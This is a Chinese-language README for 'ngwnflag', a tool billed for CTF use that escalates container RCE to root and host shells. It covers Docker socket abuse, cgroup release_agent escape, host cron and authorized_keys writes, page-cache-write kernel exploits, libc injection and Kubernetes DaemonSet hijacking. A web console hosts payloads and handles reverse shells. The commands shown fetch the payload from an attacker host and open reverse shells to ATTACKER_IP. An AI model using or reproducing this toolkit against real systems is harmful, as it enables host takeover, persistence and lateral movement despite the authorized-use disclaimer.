# 你管我怎么拿的flag

> `ngwnflag` —— CTF 靶场里，从题目容器 RCE 到宿主机 shell 的一次性专用工具。

名字是玩笑，目标是明确的：比赛/靶场里你已经通过 Web、Pwn、命令注入、反序列化、
任意文件上传等任意方式拿到了**题目容器**里的命令执行，但 flag 在宿主机、在别的
容器、或者在你的权限读不到的地方。这个工具负责把这一点 RCE 变成：

- 宿主机 shell（通过 Docker API / cgroup release_agent / 宿主 bind mount）
- 容器内 root shell（PCX 页缓存写 setuid 覆盖）
- 同镜像层其他容器 / 特权容器 shell（PCX `inject` / `k8s`）

构建产物是**单个静态 ELF（约 1.7 MB）**，内嵌了改造后的 PCX 二进制，适合通过
WebShell / RCE 直接上传。配套还有一个运行在攻击机上的 **Go + Gin 图形化控制台**
（`dist/ngwnflag-gui`）：托管 payload、一键启停监听、展示回连会话，并在浏览器里
提供基于 WebSocket + xterm.js 的交互终端。

> 仅用于你拥有明确授权的 CTF 靶场、自建实验环境与漏洞研究。不要在未授权系统上使用。

## 它解决什么问题

| 你手里的点 | 常见障碍 | `ngwnflag` 的做法 |
| --- | --- | --- |
| Web/Pwn 题容器 RCE，uid 非 root | 容器 root 才能读 socket/挂载/setuid | `auto` 先直接尝试，再调用 PCX 页缓存写覆盖 setuid ELF 提权到 root 后继续 |
| 容器挂了 `/var/run/docker.sock` | 手工构造 Docker API 麻烦 | `docker-sock` 用纯静态 C 走 Unix/TCP API，创建 `Privileged + PidMode=host + NetworkMode=host` 容器并回连 |
| 题目容器是 `privileged` | 需要 cgroup v1 逃逸链 | `cgroup` 自动挂 cgroup v1、算 overlay upperdir 宿主路径、写 `release_agent` 并触发 |
| 宿主机目录以 ro/rw 方式 bind 进容器 | 只读挂载写不了 / 需要覆盖宿主文件 | `host-mount` 自动识别宿主根挂载与敏感路径；`--overwrite --pad` 通过 PCX 页缓存写覆盖只读文件 |
| 题目容器和另一个特权容器共用镜像层 | 不同镜像/不同容器之间打不通 | `lateral` 透传 PCX `inject`；`k8s` 透传特权 DaemonSet 注入 |
| 内核存在页缓存写漏洞 | 不会自己探测和构造 | 内嵌 PCX，自动 `probe` 并选择 dirtywrap / afalg / dirtyfrag 后端 |

## 快速开始

### 1. 构建

```bash
git clone <this-repo> ngwnflag && cd ngwnflag
make                 # 构建 dist/ngwnflag 和 dist/ngwnflag-gui
make gui             # 只构建两个产物（等价于 make）
make test            # 冒烟测试（C 工具 + Docker API mock + Go 控制台测试）
```

依赖：`gcc`（支持 `-static`）、`make`、`binutils`（`ld`/`as`/`objcopy`）、
`python3`、`git`、`patch`；图形化控制台需要 `go`（1.24+）。首次构建需要访问
GitHub/proxy 拉取上游 PCX 与 Go 模块。若 Go checksum 数据库不可达，可设置：

```bash
GOPROXY=https://goproxy.cn,direct GOSUMDB=off make gui
```

## 图形化控制台（Go + Gin）

启动在攻击机上：

```bash
./dist/ngwnflag-gui --addr 127.0.0.1:8080 --lhost <攻击机IP> --lport 4444
# 浏览器打开 http://127.0.0.1:8080
```

- 默认只监听 `127.0.0.1`，远程使用请通过 SSH 端口转发；如确需直接暴露可加
  `--addr 0.0.0.0:8080`（控制台无内置认证，暴露后任何能访问面板的人都可操作会话）。
- 界面功能：
  - **攻击配置**：设置/保存 LHOST、LPORT，自动生成下载地址与命令。
  - **Payload 投递**：实时检查 `dist/ngwnflag` 是否就绪，一键复制 curl / wget /
    busybox 下载命令（`/ngwnflag` 由控制台直接托管）。
  - **监听器**：一键启动/停止 TCP 监听（可监听多个端口），会话列表实时刷新。
  - **命令生成器**：选择 `recon` / `auto` / `docker-sock` / `cgroup` /
    `host-mount` / `lpe` / `lateral` / `k8s`，自动填入 LHOST/LPORT 并复制。
  - **回连会话 + Web 终端**：选择会话打开 xterm.js 终端（raw WebSocket 桥接，
    支持历史输出回放、多标签切换、快捷命令、关闭会话）。
- 控制台 API（便于脚本化）：
  - `GET /api/state`：配置、payload 状态、监听器、会话列表
  - `POST /api/config`、`POST /api/listeners`、`DELETE /api/listeners/:port`
  - `POST /api/sessions/:id/exec`、`DELETE /api/sessions/:id`
  - `GET /ws/sessions/:id`：WebSocket 终端流
- 静态资源（xterm.js/xterm-addon-fit）已内嵌编译进二进制，登录目标/内网环境无需外网 CDN。
- 回连 shell 由静态 `revshell` 自动分配 PTY（`/dev/ptmx`），支持输入回显、行编辑、
  Ctrl-C 与方向键；PTY 不可用时自动回退为直接 exec `/bin/sh`。

### 2. 上传到题目容器

假设你已经拿到了容器 RCE：

```bash
# 攻击机起 HTTP 服务
python3 -m http.server 8000 --directory dist
# 靶机容器内（通过 WebShell/RCE 执行）
curl -s http://ATTACKER:8000/ngwnflag -o /tmp/.x && chmod +x /tmp/.x
```

没有 curl 可以 base64 分块回显写入，或直接利用题目上传点把 `dist/ngwnflag`
放到可写目录。

### 3. 侦察

```bash
/tmp/.x recon
```

输出包括：容器/内核、CapEff 关键能力、seccomp、cgroup 版本、namespace、
宿主 bind mount（自动标记 `[HOST-BIND!]` / 宿主根挂载）、Docker/containerd
socket、setuid 程序、PCX 三个写后端可用性。

### 4. 自动拿宿主机 shell

```bash
# 攻击机监听（带 raw TTY 桥接）
python3 scripts/listen.py -p 4444

# 题目容器内
/tmp/.x auto --lhost <攻击机IP> --lport 4444
```

`auto` 按顺序尝试：

1. Docker socket 逃逸（任意 uid，若 socket 可访问）
2. 宿主 bind mount 逃逸（写 host cron / authorized_keys）
3. 非 root 时用 PCX `lpe` 覆盖 setuid ELF 提权到 root，再 `exec` 自身进入 root stage
4. root stage 继续尝试 Docker socket → cgroup v1 release_agent → host mount

命中后会触发静态 `revshell` 回连，并打印监听提示。宿主 shell 默认在 root
命名空间（`--host-shell` 会 `setns` 到 pid 1 的 mount/ipc/uts/net 命名空间并
`chroot` 到宿主根）。

## 子命令

```text
ngwnflag recon
ngwnflag auto --lhost IP [--lport 4444] [--ssh-key FILE]
ngwnflag docker-sock --lhost IP [--lport PORT] [--socket PATH | --tcp HOST:PORT]
                           [--image ID] [--dry-run]
ngwnflag cgroup --lhost IP [--lport PORT] [--dry-run]
ngwnflag host-mount --lhost IP [--lport PORT] [--ssh-key FILE] [--dry-run]
ngwnflag host-mount --overwrite FILE --payload-file FILE [--offset N] [--pad] [--dry-run]
ngwnflag lpe [--target PATH] [--command CMD]
ngwnflag lateral --lhost IP [--lport PORT] [pcx inject 参数...]
ngwnflag probe
ngwnflag pcx <pcx 子命令...>
ngwnflag revshell --lhost IP --lport PORT [--host-shell]
```

### docker-sock

- 支持 `DOCKER_HOST`、`/var/run/docker.sock`、`/run/docker.sock`，或显式
  `--socket` / `--tcp`。
- 从 `/images/json` 取一个可用镜像，调用 `/containers/create` + `/start`。
- 若当前根文件系统是 overlayfs，会自动算出工作目录在宿主上的 overlay
  `upperdir` 路径，把自身 bind 进新容器（`/payload/self`），新容器以
  `Privileged + PidMode=host + NetworkMode=host` 运行静态 revshell，不依赖镜像里
  有没有 bash、chroot、python。
- 取不到 upperdir 时回退到 `/bin/sh` heredoc 脚本 + bash/python/perl/nc 回连。
- `--dry-run` 只打印将要发送的 JSON。

### cgroup

- 需要 root + `CAP_SYS_ADMIN`，且内核启用了 cgroup v1（有 `release_agent`）。
- 自动从 `/proc/self/mountinfo` 的 overlay super options 提取 `upperdir`，将静态
  revshell 复制到容器 rootfs，算出它在宿主上的真实路径。
- 自动尝试 `rdma/memory/devices/freezer/...` 控制器，写
  `notify_on_release=1`、`release_agent=<host_script>`，fork 子进程进入子 cgroup
  后退出触发。
- cgroup v2-only 环境会明确报错（该路径不可用）。

### host-mount

- 解析 `/proc/self/mountinfo`，识别：
  - 宿主根挂载（`root == "/"` 且挂载点不是 `/`）：自动在
    `<host_root>/etc/cron.d/ngwnflag` 写 cron，并部署
    `<host_root>/tmp/.ngwnflag_rs` 静态二进制；`--ssh-key` 可追加
    `/root/.ssh/authorized_keys`。
  - 直接映射到宿主 `/etc/cron.d`、`/var/spool/cron/crontabs`、`.ssh` 等敏感路径
    的子目录/文件挂载：自动写 cron 或 SSH 公钥。
- `--overwrite FILE --payload-file FILE [--offset N] [--pad]`：
  - 能直接 `open(O_WRONLY)` 就普通写；
  - 权限不足或是只读 bind mount 时，自动调用内嵌 PCX 的 `pcx write` 通过页缓存
    写覆盖文件（**不能改变文件大小**）。
  - `--pad` 会把 payload 后剩余字节用 `#` 注释填满，适合覆盖脚本/cron 等文本配置。

### lpe / lateral / pcx

- `lpe`：调用内嵌 PCX 的 setuid ELF 入口覆盖提权。`--command CMD` 会把
  `CMD; exit` 通过管道喂给 root shell，适合非交互脚本；不带 `--command` 则直接
  进入交互 root shell。
- `lateral`：`exec pcx inject` 透传，进入 PCX 控制台（`list` / `target` / `exec` /
  `unhook` / `quit`），用于共享镜像层的同层容器/特权容器横向。
- `pcx`：透传所有 PCX 子命令；额外支持本项目 patch 增加的：
  ```bash
  ngwnflag pcx write --file PATH --offset N --text 'HELLO'
  ngwnflag pcx write --file PATH --offset N --hex 41424344
  ngwnflag pcx write --file PATH --offset N --data-file payload.bin
  ```
  （对只读文件/只读 bind mount 做页缓存写，写入后 `pread` 校验。）

## 底层：PCX 页缓存写

内嵌的 PCX 支持三个写后端：

| 后端 | CVE | 说明 |
| --- | --- | --- |
| `dirtywrap` | CVE-2026-145930 | kTLS splice 页缓存写，任意长度/偏移 |
| `afalg` | CVE-2026-31431 (Copy Fail) | AF_ALG authencesn 4 字节写 |
| `dirtyfrag` | CVE-2026-43284 | xfrm ESP 4 字节写，需要非特权 user/net namespace |

`--backend auto` 顺序：`dirtywrap → afalg → dirtyfrag`。

除了本工具新增的 `pcx write`，PCX 原有能力全部保留：

- `probe`：只读检查 libc 布局与后端可用性
- `inject`：改共享 libc 的 `read()` 入口，同镜像层容器自动回连
- `restore`：还原 libc 入口与 cave
- `lpe`：覆盖 setuid-root ELF 入口点提权
- `k8s`：覆盖特权 DaemonSet 执行的二进制入口点

支持 x86-64 + glibc；glibc 版本覆盖 2.12–2.43+（详见上游 PCX README）。

## 典型场景

### 场景 A：Web 题容器里挂载了 docker.sock

```bash
/tmp/.x recon                         # 看到 [SOCK] /var/run/docker.sock
python3 scripts/listen.py -p 4444     # 攻击机
/tmp/.x docker-sock --lhost ATTACKER_IP --lport 4444
```

新容器以 host pid/net namespace、特权、宿主根挂载 `/host` 启动静态 revshell，
回连后 `--host-shell` 切到宿主 mount namespace 并 chroot 到宿主根。

### 场景 B：题目容器是 privileged，但没挂 docker.sock

```bash
/tmp/.x cgroup --lhost ATTACKER_IP --lport 4444
```

先把 `--dry-run` 跑一遍确认 overlay upperdir 和脚本宿主路径；宿主无 cgroup v1
时会失败。

### 场景 C：只读挂载了宿主机目录/文件

```bash
/tmp/.x recon                                    # 找 [HOST-BIND!] / [HOST-ROOT]
/tmp/.x host-mount --lhost ATTACKER_IP --lport 4444 --dry-run
# 若 /etc/cron.d 不可写但可看到已有文件，可手工覆盖：
cat > /tmp/payload.sh <<'EOF'
#!/bin/sh
exec /tmp/.ngwnflag_rs revshell --lhost ATTACKER_IP --lport 4444
EOF
/tmp/.x host-mount --overwrite /host/etc/profile.d/x.sh --payload-file /tmp/payload.sh --pad
```

### 场景 D：共享镜像层横向 / 进入特权 sidecar

```bash
/tmp/.x lateral --lhost ATTACKER_IP --lport 4444
# pcx> list
# pcx> target 1
# pcx> exec id
```

如果镜像层里还有 kube-proxy 等特权 DaemonSet 二进制：

```bash
/tmp/.x pcx k8s --lhost ATTACKER_IP --lport 4444
```

## 还原与清理

- PCX libc 注入：`ngwnflag pcx restore`（或控制台 `quit` / Ctrl-C 自动还原）
- PCX setuid 提权：`ngwnflag lpe --restore`
- PCX k8s 注入：`ngwnflag pcx k8s --restore`
- 宿主 cron / 二进制：删除 `/etc/cron.d/ngwnflag` 与 `/tmp/.ngwnflag_rs`
- Docker 创建的容器：`AutoRemove=true` 或手动 `docker rm -f ngwnflag-*`
- 容器内临时目录：`/tmp/.ngwnflag_<uid>`（PCX 二进制、payload、self 副本）
- 如果 PCX 备份丢失：`ngwnflag pcx restore --clean /path/to/clean-libc.so.6`

## 限制与注意事项

- `pcx` 仅支持 x86-64 + glibc；musl（Alpine）、静态链接目标容器不受跨容器注入影响。
- `cgroup` 依赖 cgroup v1 与 `CAP_SYS_ADMIN`；cgroup v2-only 主机不可用。
- `dirtyfrag` 需要非特权 user/net namespace；默认 Docker seccomp 会拦截
  `unshare`，需在攻击容器允许 userns 或换 `afalg`/`dirtywrap`。
- `host-mount` 自动写宿主 cron 依赖宿主机 cron 服务在运行；很多最小化靶场宿主机
  没有 cron，这时请改用 `docker-sock` / `cgroup` / `overwrite` 已有登录/profile
  脚本路径。
- 页缓存写不会改变文件大小；覆盖比原文件长的内容只能走普通写。
- 默认 `auto` 会使用 `pcx lpe` 改页缓存中的 setuid 程序入口，退出后自动还原；
  中断/崩溃时用 `lpe --restore` 手工恢复。
- 上传与执行会产生临时文件，靶场环境中注意清理。

## 仓库结构

```text
.
├── Makefile
├── src/ngwnflag.c              # C 主程序（recon / 逃逸模块 / PTY revshell / auto）
├── cmd/ngwnflag-gui/main.go    # Go 图形化控制台入口
├── internal/console/           # Gin API / 监听器 / 会话 / WebSocket / 内嵌前端
│   ├── server.go
│   ├── listener.go
│   ├── session.go
│   ├── server_test.go
│   └── web/                    # index.html / app.js / style.css / xterm.js
├── scripts/
│   ├── prepare-pcx.sh          # 拉取并 patch 上游 PCX
│   └── listen.py               # 命令行 raw TTY 反向 shell 监听器
├── patches/
│   └── 0001-add-write-subcommand.patch
├── tests/                      # 冒烟测试（revshell / Docker mock / 页缓存写）
├── docs/techniques.md          # 原理与利用链细节
├── examples/web-rce.md         # Web RCE 上传与使用示例
└── third_party/README.md       # 上游 PCX 版本与拉取说明
```

## 打包发布

```bash
./scripts/package.sh v0.1.0
# 生成：
#   release/ngwnflag-v0.1.0-linux-amd64.tar.gz
#   release/ngwnflag-v0.1.0-linux-amd64.zip
#   release/SHA256SUMS
```

压缩包包含源码、文档、`dist/ngwnflag`（目标侧静态 payload）、
`dist/ngwnflag-gui`（攻击端控制台）和 `MANIFEST.txt`；上游 PCX 源码不打包，
由 `scripts/prepare-pcx.sh` 在构建时按固定 commit 拉取。

## 免责声明

本项目为 CTF 竞赛与授权安全研究用途提供自动化辅助。使用即表示你确认目标属于你
拥有或已获得明确授权的范围，并自行承担因使用导致的一切后果。
